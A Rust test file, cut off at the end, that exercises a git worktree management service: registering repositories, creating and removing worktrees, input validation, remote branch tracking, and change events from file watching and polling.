//! Service tests against real git repositories in temporary directories.

use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::Duration;

use tokio::sync::broadcast::Receiver;
use workspace_protocol::agents::PullStepChecks;
use workspace_protocol::worktrees::{
    ChangeRepoSetup, PullChecks, PullRequest, PullReview, PullState, RepoPulls, RunSetup,
    SetupSource, SetupState, WorktreeSetup,
};
use workspace_protocol::Event;

use super::*;
use crate::EventBus;

/// Runs git for test setup, ignoring the user's and the system's git config.
fn git(dir: &Path, args: &[&str]) -> String {
    let output = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args([
            "-c",
            "user.name=Test",
            "-c",
            "user.email=test@example.invalid",
            "-c",
            "commit.gpgsign=false",
            "-c",
            "init.defaultBranch=main",
        ])
        .args(args)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env_remove("GIT_DIR")
        .env_remove("GIT_WORK_TREE")
        .env_remove("GIT_INDEX_FILE")
        .output()
        .expect("git runs");
    assert!(
        output.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8_lossy(&output.stdout).trim().to_string()
}

/// Makes every later git command in the repository at `dir` hang: its config
/// includes a pipe that nobody writes to. Stands in for a dead network mount.
pub(super) fn get_git_stuck(dir: &Path) {
    let pipe = dir.join(".git/stuck");
    let made = Command::new("mkfifo").arg(&pipe).status().unwrap();
    assert!(made.success());
    git(dir, &["config", "include.path", pipe.to_str().unwrap()]);
}

pub(super) struct Fixture {
    _tmp: tempfile::TempDir,
    /// Canonical, because git reports canonical paths.
    pub(super) root: PathBuf,
    pub(super) service: Service,
    ctx: Context,
}

impl Fixture {
    pub(super) fn new() -> Self {
        Self::with(watch::Options::default())
    }

    /// Watches folders, with a short wait and no regular look.
    fn watching() -> Self {
        Self::with(watch::Options {
            quiet: Duration::from_millis(20),
            poll: Duration::from_secs(3600),
            watch: true,
        })
    }

    /// Watches nothing and looks at every repository often.
    fn polling() -> Self {
        Self::with(watch::Options {
            quiet: Duration::from_millis(20),
            poll: Duration::from_millis(30),
            watch: false,
        })
    }

    fn with(options: watch::Options) -> Self {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().canonicalize().unwrap();
        let ctx = Context {
            events: EventBus::new(),
            data_dir: root.join("data"),
        };
        Self {
            service: Service::with_options(ctx.clone(), options),
            ctx,
            root,
            _tmp: tmp,
        }
    }

    /// A repository named `name` with one commit on `main`.
    fn repo(&self, name: &str) -> PathBuf {
        let dir = self.root.join(name);
        std::fs::create_dir_all(&dir).unwrap();
        git(&dir, &["init", "--quiet", "--initial-branch=main"]);
        std::fs::write(dir.join("README.md"), "hello\n").unwrap();
        git(&dir, &["add", "."]);
        git(&dir, &["commit", "--quiet", "-m", "first"]);
        dir
    }

    pub(super) async fn registered(&self, name: &str) -> (PathBuf, Repo) {
        let dir = self.repo(name);
        let repo = self.service.add_repo(dir.to_str().unwrap()).await.unwrap();
        (dir, repo)
    }
}

fn create(repo: &Repo, branch: &str) -> CreateWorktree {
    CreateWorktree {
        repo: repo.id.clone(),
        branch: branch.into(),
        new_branch: None,
        base: None,
        path: None,
        workspace: None,
    }
}

fn remove(repo: &Repo, path: &str, force: bool) -> RemoveWorktree {
    RemoveWorktree {
        repo: repo.id.clone(),
        path: path.into(),
        force,
    }
}

fn invalid(error: Error) -> String {
    match error {
        Error::Invalid(message) => message,
        other => panic!("expected Invalid, got {other:?}"),
    }
}

#[tokio::test]
async fn adding_a_repo_registers_it_once_and_persists_it() {
    let fx = Fixture::new();
    let dir = fx.repo("alpha");
    let mut events = fx.ctx.events.subscribe();

    let repo = fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();
    assert_eq!(repo.path, dir.to_str().unwrap());
    assert_eq!(repo.name, "alpha");

    let listed = events.try_recv().unwrap();
    assert_eq!(
        (listed.topic.as_str(), listed.kind.as_str()),
        ("worktrees", "listed")
    );
    assert_eq!(
        listed.payload,
        json!({ "repo": repo.path, "repo_id": repo.id, "worktrees": [dir] })
    );
    let event = events.try_recv().unwrap();
    assert_eq!(
        (event.topic.as_str(), event.kind.as_str()),
        ("worktrees", "changed")
    );
    assert_eq!(event.payload["repo"], repo.path);

    // Adding it again, with surrounding whitespace, changes nothing.
    let again = fx
        .service
        .add_repo(&format!("  {}  ", dir.display()))
        .await
        .unwrap();
    assert_eq!(again, repo);
    assert_eq!(fx.service.repos(), vec![repo.clone()]);

    // A new service over the same data directory still knows it.
    let reloaded = Service::new(fx.ctx.clone());
    assert_eq!(reloaded.repos(), vec![repo]);
    assert!(fx.root.join("data/worktrees/repos.json").is_file());
}

#[tokio::test]
async fn what_the_app_has_open_is_remembered_and_told() {
    let fx = Fixture::new();
    let (_, alpha) = fx.registered("alpha").await;
    let (_, beta) = fx.registered("beta").await;
    let change = |opened: &[&str], closed: &[&str]| ChangeOpenRepos {
        opened: opened.iter().map(|path| path.to_string()).collect(),
        closed: closed.iter().map(|path| path.to_string()).collect(),
    };
    // No app has said: that is not the same as nothing being open.
    assert_eq!(fx.service.open_repos(), None);

    let mut events = fx.ctx.events.subscribe();
    let open = |service: &Service, opened: &[&str], closed: &[&str]| {
        service.change_open_repos(&change(opened, closed)).unwrap()
    };
    assert_eq!(
        open(&fx.service, &[&alpha.path, "/not/registered"], &[]),
        vec![alpha.path.clone()]
    );
    assert_eq!(
        open(&fx.service, &[&beta.path], &[]),
        vec![beta.path.clone(), alpha.path.clone()]
    );
    // Told again at the next launch, nothing moves.
    assert_eq!(
        open(&fx.service, &[&alpha.path, &beta.path], &[]),
        vec![beta.path.clone(), alpha.path.clone()]
    );
    let mut told = 0;
    while let Ok(event) = events.try_recv() {
        told += usize::from(event.kind == "open");
    }
    assert_eq!(told, 2, "one event for each change, none without");

    let reloaded = Service::new(fx.ctx.clone());
    assert_eq!(
        reloaded.open_repos(),
        Some(vec![beta.path.clone(), alpha.path.clone()])
    );
    assert_eq!(
        open(&reloaded, &[], &[&beta.path]),
        vec![alpha.path.clone()]
    );
    reloaded.remove_repo(&alpha.id).unwrap();
    assert_eq!(reloaded.open_repos(), Some(Vec::new()));
}

#[tokio::test]
async fn adding_a_subdirectory_or_a_linked_worktree_registers_the_main_repo() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    std::fs::create_dir_all(dir.join("src/deep")).unwrap();
    let linked = fx.service.create(create(&repo, "feature")).await.unwrap();

    let from_subdir = fx
        .service
        .add_repo(dir.join("src/deep").to_str().unwrap())
        .await
        .unwrap();
    let from_linked = fx.service.add_repo(&linked.path).await.unwrap();
    assert_eq!(from_subdir, repo);
    assert_eq!(from_linked, repo);
    assert_eq!(fx.service.repos().len(), 1);
}

#[tokio::test]
async fn adding_something_that_is_not_a_repo_is_refused_with_a_reason() {
    let fx = Fixture::new();
    let plain = fx.root.join("plain");
    std::fs::create_dir_all(&plain).unwrap();

    let message = invalid(
        fx.service
            .add_repo(plain.to_str().unwrap())
            .await
            .unwrap_err(),
    );
    assert!(message.contains("is not a git repository"), "{message}");

    let message = invalid(
        fx.service
            .add_repo(fx.root.join("missing").to_str().unwrap())
            .await
            .unwrap_err(),
    );
    assert!(message.contains("is not a directory"), "{message}");

    let message = invalid(fx.service.add_repo("relative/path").await.unwrap_err());
    assert!(message.contains("absolute"), "{message}");

    let message = invalid(fx.service.add_repo("   ").await.unwrap_err());
    assert!(message.contains("empty"), "{message}");

    assert!(fx.service.repos().is_empty());
}

#[tokio::test]
async fn removing_a_repo_forgets_it_but_leaves_the_files() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let mut events = fx.ctx.events.subscribe();

    fx.service.remove_repo(&repo.id).unwrap();
    assert!(fx.service.repos().is_empty());
    assert!(dir.join("README.md").is_file());
    assert_eq!(events.try_recv().unwrap().payload["repo"], repo.path);
    assert!(Service::new(fx.ctx.clone()).repos().is_empty());

    assert!(matches!(
        fx.service.remove_repo(&repo.id),
        Err(Error::NotFound(_))
    ));
}

#[tokio::test]
async fn a_fresh_repo_lists_its_main_worktree() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;

    let worktrees = fx.service.worktrees(&repo.id).await.unwrap();
    assert_eq!(worktrees.len(), 1);
    let main = &worktrees[0];
    assert_eq!(main.repo, repo.id);
    assert_eq!(main.path, dir.to_str().unwrap());
    assert_eq!(main.branch.as_deref(), Some("main"));
    assert_eq!(
        main.head.as_deref(),
        Some(git(&dir, &["rev-parse", "HEAD"]).as_str())
    );
    assert!(main.main);
    assert!(!main.detached && !main.bare && !main.locked && !main.prunable && !main.dirty);
}

#[tokio::test]
async fn creating_a_worktree_makes_a_new_branch_in_a_sibling_directory() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let mut events = fx.ctx.events.subscribe();

    let created = fx
        .service
        .create(create(&repo, "feat/login"))
        .await
        .unwrap();
    let expected = fx.root.join("alpha-feat-login");
    assert_eq!(created.path, expected.to_str().unwrap());
    assert_eq!(created.branch.as_deref(), Some("feat/login"));
    assert!(!created.main && !created.dirty);
    assert!(expected.join("README.md").is_file());
    assert_eq!(events.try_recv().unwrap().payload["repo"], repo.path);

    let worktrees = fx.service.worktrees(&repo.id).await.unwrap();
    assert_eq!(worktrees.len(), 2);
    assert!(worktrees[0].main);
    assert_eq!(worktrees[0].path, dir.to_str().unwrap());
    assert_eq!(worktrees[1], created);
}

#[tokio::test]
#[ignore = "slow"]
async fn creating_a_worktree_can_use_an_existing_branch_a_base_and_a_chosen_path() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let first = git(&dir, &["rev-parse", "HEAD"]);
    std::fs::write(dir.join("second.txt"), "2\n").unwrap();
    git(&dir, &["add", "."]);
    git(&dir, &["commit", "--quiet", "-m", "second"]);
    git(&dir, &["branch", "existing", &first]);

    // An existing branch is checked out, not recreated.
    let existing = fx.service.create(create(&repo, "existing")).await.unwrap();
    assert_eq!(existing.branch.as_deref(), Some("existing"));
    assert_eq!(existing.head.as_deref(), Some(first.as_str()));

    // A new branch from a base, at a path the caller chose.
    let chosen = fx.root.join("elsewhere/custom");
    let based = fx
        .service
        .create(CreateWorktree {
            base: Some(first.clone()),
            path: Some(chosen.to_str().unwrap().into()),
            new_branch: Some(true),
            ..create(&repo, "from-first")
        })
        .await
        .unwrap();
    assert_eq!(based.path, chosen.to_str().unwrap());
    assert_eq!(based.head.as_deref(), Some(first.as_str()));
    assert!(!chosen.join("second.txt").exists());
}

#[tokio::test]
#[ignore = "slow"]
async fn create_reports_bad_input_and_git_failures_as_invalid() {
    let fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;

    for (branch, expected) in [
        ("", "empty"),
        ("--orphan", "cannot start with '-'"),
        ("has space", "not a valid branch name"),
        ("a..b", "not a valid branch name"),
    ] {
        let message = invalid(fx.service.create(create(&repo, branch)).await.unwrap_err());
        assert!(message.contains(expected), "{branch:?}: {message}");
    }

    let message = invalid(
        fx.service
            .create(CreateWorktree {
                path: Some("relative".into()),
                ..create(&repo, "ok")
            })
            .await
            .unwrap_err(),
    );
    assert!(message.contains("absolute"), "{message}");

    let message = invalid(
        fx.service
            .create(CreateWorktree {
                base: Some("--detach".into()),
                ..create(&repo, "ok")
            })
            .await
            .unwrap_err(),
    );
    assert!(message.contains("cannot start with '-'"), "{message}");

    // Git's own refusals come back readable: `main` is already checked out,
    // an explicit new branch that exists, and an unknown base.
    let message = invalid(fx.service.create(create(&repo, "main")).await.unwrap_err());
    assert!(
        message.contains("already") && !message.contains("fatal:"),
        "{message}"
    );

    let message = invalid(
        fx.service
            .create(CreateWorktree {
                new_branch: Some(true),
                ..create(&repo, "main")
            })
            .await
            .unwrap_err(),
    );
    assert!(message.contains("already exists"), "{message}");

    let message = invalid(
        fx.service
            .create(CreateWorktree {
                base: Some("no-such-ref".into()),
                ..create(&repo, "ok")
            })
            .await
            .unwrap_err(),
    );
    assert!(message.contains("no-such-ref"), "{message}");

    assert!(matches!(
        fx.service
            .create(CreateWorktree {
                repo: "nope".into(),
                ..create(&repo, "ok")
            })
            .await,
        Err(Error::NotFound(_))
    ));

    // Nothing was created along the way.
    assert_eq!(fx.service.worktrees(&repo.id).await.unwrap().len(), 1);
}

#[tokio::test]
#[ignore = "slow"]
async fn dirty_detached_and_locked_worktrees_are_reported() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let head = git(&dir, &["rev-parse", "HEAD"]);

    let detached = fx.root.join("detached");
    git(
        &dir,
        &[
            "worktree",
            "add",
            "--quiet",
            "--detach",
            detached.to_str().unwrap(),
        ],
    );
    let locked = fx.service.create(create(&repo, "locked")).await.unwrap();
    git(
        &dir,
        &["worktree", "lock", "--reason", "in use", &locked.path],
    );
    std::fs::write(dir.join("untracked.txt"), "new\n").unwrap();

    let worktrees = fx.service.worktrees(&repo.id).await.unwrap();
    assert_eq!(worktrees.len(), 3);

    assert!(worktrees[0].dirty, "an untracked file makes main dirty");

    let found = worktrees
        .iter()
        .find(|w| w.path == detached.to_str().unwrap())
        .unwrap();
    assert!(found.detached);
    assert_eq!(found.branch, None);
    assert_eq!(found.head.as_deref(), Some(head.as_str()));
    assert!(!found.main && !found.dirty);

    let found = worktrees.iter().find(|w| w.path == locked.path).unwrap();
    assert!(found.locked);
    assert!(!found.detached);
}

#[tokio::test]
#[ignore = "slow"]
async fn a_worktree_whose_directory_was_deleted_is_prunable() {
    let fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let created = fx.service.create(create(&repo, "gone")).await.unwrap();
    std::fs::remove_dir_all(&created.path).unwrap();

    let worktrees = fx.service.worktrees(&repo.id).await.unwrap();
    let gone = worktrees.iter().find(|w| w.path == created.path).unwrap();
    assert!(gone.prunable);
    assert!(!gone.dirty);

    // It can still be removed, which clears git's record of it.
    fx.service
        .remove(remove(&repo, &created.path, false))
        .await
        .unwrap();
    assert_eq!(fx.service.worktrees(&repo.id).await.unwrap().len(), 1);
}

#[tokio::test]
async fn a_bare_repo_lists_as_bare_and_can_have_worktrees() {
    let fx = Fixture::new();
    let source = fx.repo("source");
    let bare = fx.root.join("project.git");
    git(
        &fx.root,
        &[
            "clone",
            "--quiet",
            "--bare",
            source.to_str().unwrap(),
            bare.to_str().unwrap(),
        ],
    );

    let repo = fx.service.add_repo(bare.to_str().unwrap()).await.unwrap();
    assert_eq!(repo.name, "project.git");
    let worktrees = fx.service.worktrees(&repo.id).await.unwrap();
    assert_eq!(worktrees.len(), 1);
    assert!(worktrees[0].bare && worktrees[0].main && !worktrees[0].dirty);
    assert_eq!(worktrees[0].branch, None);

    let created = fx.service.create(create(&repo, "work")).await.unwrap();
    assert_eq!(
        created.path,
        fx.root.join("project-work").to_str().unwrap(),
        "the default path drops the .git suffix"
    );
    assert!(!created.bare && !created.main);
}

#[tokio::test]
#[ignore = "slow"]
async fn removing_a_worktree_deletes_it_and_publishes_a_change() {
    let fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let created = fx.service.create(create(&repo, "feature")).await.unwrap();
    let mut events = fx.ctx.events.subscribe();

    fx.service
        .remove(remove(&repo, &created.path, false))
        .await
        .unwrap();
    assert!(!Path::new(&created.path).exists());
    assert_eq!(fx.service.worktrees(&repo.id).await.unwrap().len(), 1);
    assert_eq!(events.try_recv().unwrap().payload["repo"], repo.path);
}

#[tokio::test]
#[ignore = "slow"]
async fn removing_a_dirty_or_locked_worktree_needs_force() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;

    let dirty = fx.service.create(create(&repo, "dirty")).await.unwrap();
    std::fs::write(Path::new(&dirty.path).join("wip.txt"), "wip\n").unwrap();
    let mut events = fx.ctx.events.subscribe();
    let message = invalid(
        fx.service
            .remove(remove(&repo, &dirty.path, false))
            .await
            .unwrap_err(),
    );
    assert!(message.contains("modified or untracked files"), "{message}");
    assert!(Path::new(&dirty.path).join("wip.txt").is_file());
    assert!(
        events.try_recv().is_err(),
        "a refused removal publishes nothing"
    );
    fx.service
        .remove(remove(&repo, &dirty.path, true))
        .await
        .unwrap();
    assert!(!Path::new(&dirty.path).exists());

    let locked = fx.service.create(create(&repo, "locked")).await.unwrap();
    git(&dir, &["worktree", "lock", &locked.path]);
    let message = invalid(
        fx.service
            .remove(remove(&repo, &locked.path, false))
            .await
            .unwrap_err(),
    );
    assert!(message.contains("locked"), "{message}");
    fx.service
        .remove(remove(&repo, &locked.path, true))
        .await
        .unwrap();
    assert_eq!(fx.service.worktrees(&repo.id).await.unwrap().len(), 1);
}

#[tokio::test]
async fn the_main_worktree_and_unlisted_paths_are_never_removed() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let other = fx.repo("other");

    let message = invalid(
        fx.service
            .remove(remove(&repo, dir.to_str().unwrap(), true))
            .await
            .unwrap_err(),
    );
    assert!(message.contains("main worktree"), "{message}");
    assert!(dir.join("README.md").is_file());

    // A real directory, even a real repository, that is not one of this
    // repository's worktrees.
    assert!(matches!(
        fx.service
            .remove(remove(&repo, other.to_str().unwrap(), true))
            .await,
        Err(Error::NotFound(_))
    ));
    assert!(other.join("README.md").is_file());

    assert!(matches!(
        fx.service.remove(remove(&repo, "relative", false)).await,
        Err(Error::Invalid(_))
    ));
}

#[tokio::test]
async fn listing_everything_keeps_going_past_a_repo_that_disappeared() {
    let fx = Fixture::new();
    let (_alpha, alpha) = fx.registered("alpha").await;
    let (beta_dir, beta) = fx.registered("beta").await;
    std::fs::remove_dir_all(&beta_dir).unwrap();

    let all = fx.service.list(None).await.unwrap();
    assert_eq!(all.len(), 2);
    assert_eq!(all[0].repo, alpha);
    assert_eq!(all[0].worktrees.len(), 1);
    assert_eq!(all[0].error, None);
    assert_eq!(all[1].repo, beta);
    assert!(all[1].worktrees.is_empty());
    assert!(all[1].error.as_deref().is_some_and(|e| !e.is_empty()));

    let one = fx.service.list(Some(&alpha.id)).await.unwrap();
    assert_eq!(one.len(), 1);
    assert_eq!(one[0].repo, alpha);

    assert!(matches!(
        fx.service.list(Some("nope")).await,
        Err(Error::NotFound(_))
    ));
    assert!(matches!(
        fx.service.worktrees(&beta.id).await,
        Err(Error::Invalid(_))
    ));
}

#[tokio::test]
async fn an_unreadable_store_starts_empty_instead_of_failing() {
    let fx = Fixture::new();
    let store = fx.root.join("data/worktrees/repos.json");
    std::fs::create_dir_all(store.parent().unwrap()).unwrap();
    std::fs::write(&store, "not json").unwrap();
    assert!(Service::new(fx.ctx.clone()).repos().is_empty());
}

#[test]
fn default_path_is_a_sibling_named_after_repo_and_branch() {
    assert_eq!(
        default_path(Path::new("/code/app"), "feat/a b").unwrap(),
        PathBuf::from("/code/app-feat-a-b")
    );
    assert_eq!(
        default_path(Path::new("/code/app.git"), "v1.2_x").unwrap(),
        PathBuf::from("/code/app-v1.2_x")
    );
    assert!(default_path(Path::new("/"), "x").is_err());
}

/// A clone of a fresh repository whose `origin` also has `branch`, one commit
/// ahead of `main`. Returns the clone and that commit.
fn clone_with_remote_branch(fx: &Fixture, branch: &str) -> (PathBuf, String) {
    let origin = fx.repo("origin");
    git(&origin, &["checkout", "--quiet", "-b", branch]);
    std::fs::write(origin.join("remote.txt"), "only on the remote\n").unwrap();
    git(&origin, &["add", "."]);
    git(&origin, &["commit", "--quiet", "-m", "remote work"]);
    let commit = git(&origin, &["rev-parse", "HEAD"]);
    git(&origin, &["checkout", "--quiet", "main"]);

    let clone = fx.root.join("clone");
    git(
        &fx.root,
        &[
            "clone",
            "--quiet",
            origin.to_str().unwrap(),
            clone.to_str().unwrap(),
        ],
    );
    (clone, commit)
}

#[tokio::test]
async fn a_branch_that_only_a_remote_has_is_checked_out_and_tracked() {
    let fx = Fixture::new();
    let (clone, commit) = clone_with_remote_branch(&fx, "shared");
    let repo = fx.service.add_repo(clone.to_str().unwrap()).await.unwrap();
    assert_ne!(git(&clone, &["rev-parse", "HEAD"]), commit);

    let created = fx.service.create(create(&repo, "shared")).await.unwrap();

    assert_eq!(created.branch.as_deref(), Some("shared"));
    assert_eq!(
        created.head.as_deref(),
        Some(commit.as_str()),
        "the worktree is at the remote branch, not at main's HEAD"
    );
    assert_eq!(
        git(
            Path::new(&created.path),
            &["rev-parse", "--abbrev-ref", "shared@{upstream}"]
        ),
        "origin/shared"
    );
    assert!(Path::new(&created.path).join("remote.txt").is_file());
}

#[tokio::test]
#[ignore = "slow"]
async fn a_remote_branch_is_not_used_when_a_new_branch_or_a_base_is_asked_for() {
    let fx = Fixture::new();
    let (clone, commit) = clone_with_remote_branch(&fx, "shared");
    let repo = fx.service.add_repo(clone.to_str().unwrap()).await.unwrap();
    let main = git(&clone, &["rev-parse", "HEAD"]);

    // An explicit start point wins over a remote branch of the same name.
    let based = fx
        .service
        .create(CreateWorktree {
            base: Some("main".into()),
            ..create(&repo, "shared")
        })
        .await
        .unwrap();
    assert_eq!(based.head.as_deref(), Some(main.as_str()));
    assert_ne!(main, commit);

    // Explicitly new: a fresh branch from HEAD, as before.
    git(
        &clone,
        &["update-ref", "refs/remotes/origin/second", &commit],
    );
    let fresh = fx
        .service
        .create(CreateWorktree {
            new_branch: Some(true),
            ..create(&repo, "second")
        })
        .await
        .unwrap();
    assert_eq!(fresh.head.as_deref(), Some(main.as_str()));
}

#[tokio::test]
#[ignore = "slow"]
async fn a_branch_on_several_remotes_is_created_fresh_because_it_is_ambiguous() {
    let fx = Fixture::new();
    let (clone, commit) = clone_with_remote_branch(&fx, "shared");
    let origin = fx.root.join("origin");
    git(
        &clone,
        &["remote", "add", "second", origin.to_str().unwrap()],
    );
    git(&clone, &["fetch", "--quiet", "second"]);
    let repo = fx.service.add_repo(clone.to_str().unwrap()).await.unwrap();

    let created = fx.service.create(create(&repo, "shared")).await.unwrap();
    assert_ne!(created.head.as_deref(), Some(commit.as_str()));
    assert_eq!(
        created.head.as_deref(),
        Some(git(&clone, &["rev-parse", "HEAD"]).as_str())
    );
}

#[test]
fn a_leading_tilde_is_the_daemon_users_home_directory() {
    let home = Path::new("/home/someone");
    let expand = |path: &str| expand(path, "repository path", Some(home));

    assert_eq!(expand("~/code/repo").unwrap(), home.join("code/repo"));
    assert_eq!(expand("~").unwrap(), home);
    assert_eq!(expand("~/").unwrap(), home);
    assert_eq!(expand("  ~//code  ").unwrap(), home.join("code"));
    assert_eq!(expand("/abs/olute").unwrap(), Path::new("/abs/olute"));
    // Only a leading `~` means home.
    assert_eq!(expand("/a/~/b").unwrap(), Path::new("/a/~/b"));

    let message = invalid(expand("~other/code").unwrap_err());
    assert!(message.contains("another user's"), "{message}");
    let message = invalid(expand("code/repo").unwrap_err());
    assert!(message.contains("absolute"), "{message}");
    let message = invalid(super::expand("~/code", "repository path", None).unwrap_err());
    assert!(message.contains("home directory is unknown"), "{message}");
}

#[tokio::test]
async fn a_tilde_path_is_accepted_when_adding_a_repository() {
    let fx = Fixture::new();
    let Some(home) = dirs::home_dir() else {
        return;
    };
    // Nothing is created in the real home directory: the path is expanded,
    // found missing, and reported by its expanded name.
    let name = format!("workspace-test-missing-{}", uuid::Uuid::new_v4().simple());
    let message = invalid(fx.service.add_repo(&format!("~/{name}")).await.unwrap_err());
    assert_eq!(
        message,
        format!(
            "{} is not a directory on this machine",
            home.join(&name).display()
        )
    );
}

/// The next `worktrees` event. The limit only stops a test that will never
/// get one, so it is far longer than a busy machine needs.
async fn next_event(events: &mut Receiver<Event>) -> Event {
    tokio::time::timeout(Duration::from_secs(60), async {
        loop {
            let event = events.recv().await.expect("the bus stays open");
            if event.topic == "worktrees" {
                return event;
            }
        }
    })
    .await
    .expect("a worktrees event")
}

/// The next `worktrees` event of `kind`. Others are skipped: while git is
/// part way through removing a worktree, a look can see it changed first.
async fn next_of(events: &mut Receiver<Event>, kind: &str) -> Event {
    loop {
        let event = next_event(events).await;
        if event.kind == kind {
            return event;
        }
    }
}

/// The kinds of the `worktrees` events published so far.
fn kinds(events: &mut Receiver<Event>) -> Vec<String> {
    std::iter::from_fn(|| events.try_recv().ok())
        .filter(|event| event.topic == "worktrees")
        .map(|event| event.kind)
        .collect()
}

#[tokio::test]
async fn a_worktree_made_outside_the_service_is_announced() {
    let fx = Fixture::watching();
    let (dir, repo) = fx.registered("alpha").await;
    let path = fx.root.join("elsewhere");
    let mut events = fx.ctx.events.subscribe();

    git(
        &dir,
        &["worktree", "add", "-b", "feature", path.to_str().unwrap()],
    );

    let created = next_event(&mut events).await;
    assert_eq!(created.kind, "created");
    assert_eq!(
        created.payload,
        json!({
            "repo": repo.path,
            "repo_id": repo.id,
            "path": path,
            "branch": "feature",
            "origin": "external",
            "shown": false,
            "worktrees": [dir, path],
        })
    );
    let changed = next_event(&mut events).await;
    assert_eq!(changed.kind, "changed");
    assert_eq!(changed.payload, json!({ "repo": repo.path }));
}

#[tokio::test]
#[ignore = "slow"]
async fn a_worktree_removed_outside_the_service_is_announced() {
    let fx = Fixture::watching();
    let (dir, repo) = fx.registered("alpha").await;
    let path = fx.root.join("elsewhere");
    git(
        &dir,
        &["worktree", "add", "-b", "feature", path.to_str().unwrap()],
    );
    let mut events = fx.ctx.events.subscribe();
    assert_eq!(next_event(&mut events).await.kind, "created");
    assert_eq!(next_event(&mut events).await.kind, "changed");

    git(&dir, &["worktree", "remove", path.to_str().unwrap()]);

    let removed = next_of(&mut events, "removed").await;
    assert_eq!(
        removed.payload,
        json!({ "repo": repo.path, "repo_id": repo.id, "path": path })
    );
    assert_eq!(next_event(&mut events).await.kind, "changed");

    // The folder git keeps worktrees in went away with the last one. A
    // worktree made after that is still noticed.
    let again = fx.root.join("again");
    git(
        &dir,
        &["worktree", "add", "--detach", again.to_str().unwrap()],
    );
    let created = next_event(&mut events).await;
    assert_eq!(created.kind, "created");
    assert_eq!(created.payload["path"], json!(again));
    assert_eq!(created.payload["branch"], json!(null));
}

#[tokio::test]
#[ignore = "slow"]
async fn a_worktree_made_through_the_service_is_announced_once_as_the_apps() {
    let fx = Fixture::watching();
    let (dir, repo) = fx.registered("alpha").await;
    let mut events = fx.ctx.events.subscribe();

    let made = fx.service.create(create(&repo, "feature")).await.unwrap();

    let created = events.try_recv().unwrap();
    assert_eq!(created.kind, "created");
    assert_eq!(
        created.payload,
        json!({
            "repo": repo.path,
            "repo_id": repo.id,
            "path": made.path,
            "branch": "feature",
            "origin": "app",
            "shown": true,
            "worktrees": [dir, made.path],
        })
    );
    assert_eq!(events.try_recv().unwrap().kind, "changed");

    // The watcher sees the same change and says nothing more.
    tokio::time::sleep(Duration::from_millis(400)).await;
    assert_eq!(kinds(&mut events), Vec::<String>::new());

    fx.service
        .remove(remove(&repo, &made.path, false))
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(400)).await;
    assert_eq!(kinds(&mut events), ["removed", "changed"]);
}

#[tokio::test]
#[ignore = "slow"]
async fn worktrees_are_noticed_by_looking_regularly_when_nothing_is_watched() {
    let fx = Fixture::polling();
    let (dir, _repo) = fx.registered("alpha").await;
    let path = fx.root.join("elsewhere");
    let mut events = fx.ctx.events.subscribe();

    git(
        &dir,
        &["worktree", "add", "-b", "feature", path.to_str().unwrap()],
    );
    let created = next_event(&mut events).await;
    assert_eq!(created.kind, "created");
    assert_eq!(created.payload["origin"], "external");
    assert_eq!(created.payload["branch"], "feature");
    assert_eq!(next_event(&mut events).await.kind, "changed");

    // Deleting the folder leaves the worktree listed, as prunable: that is
    // a change, not a removal.
    std::fs::remove_dir_all(&path).unwrap();
    assert_eq!(next_event(&mut events).await.kind, "changed");

    git(&dir, &["worktree", "prune"]);
    let removed = next_of(&mut events, "removed").await;
    assert_eq!(removed.payload["path"], json!(path));
}

#[tokio::test]
#[ignore = "slow"]
async fn repositories_registered_earlier_are_watched_from_the_start() {
    let fx = Fixture::watching();
    let (dir, repo) = fx.registered("alpha").await;
    let before = fx.root.join("before");
    git(
        &dir,
        &["worktree", "add", "--detach", before.to_str().unwrap()],
    );

    // A second daemon start: same saved repositories, its own bus.
    let ctx = Context {
        events: EventBus::new(),
        data_dir: fx.ctx.data_dir.clone(),
    };
    let mut events = ctx.events.subscribe();
    let restarted = Service::with_options(
        ctx.clone(),
        watch::Options {
            quiet: Duration::from_millis(20),
            poll: Duration::from_secs(3600),
            watch: true,
        },
    );
    // Its first look: what is already there is not news.
    let seen = restarted.inner.seen(&repo.id);
    // The limit only stops a test that will never get there: starting to
    // watch folders can take seconds on a busy Mac.
    tokio::time::timeout(Duration::from_secs(60), async {
        while seen.lock().await.is_none() {
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
    })
    .await
    .expect("a first look");
    // Only the list itself is published, for whoever remembers paths.
    let listed = events.try_recv().unwrap();
    assert_eq!(listed.kind, "listed");
    assert_eq!(
        listed.payload,
        json!({ "repo": repo.path, "repo_id": repo.id, "worktrees": [dir, before] })
    );
    assert_eq!(kinds(&mut events), Vec::<String>::new());

    let after = fx.root.join("after");
    git(
        &dir,
        &["worktree", "add", "--detach", after.to_str().unwrap()],
    );
    let created = next_event(&mut events).await;
    assert_eq!(created.kind, "created");
    assert_eq!(created.payload["repo_id"], repo.id);
    assert_eq!(created.payload["path"], json!(after));
    // Git lists linked worktrees by name.
    assert_eq!(created.payload["worktrees"], json!([dir, after, before]));
}

#[tokio::test]
#[ignore = "slow"]
async fn a_removed_repository_is_no_longer_watched() {
    let fx = Fixture::watching();
    let (kept_dir, kept) = fx.registered("kept").await;
    let (gone_dir, gone) = fx.registered("gone").await;
    fx.service.remove_repo(&gone.id).unwrap();
    let mut events = fx.ctx.events.subscribe();

    let unseen = fx.root.join("unseen");
    git(
        &gone_dir,
        &["worktree", "add", "--detach", unseen.to_str().unwrap()],
    );
    let seen = fx.root.join("seen");
    git(
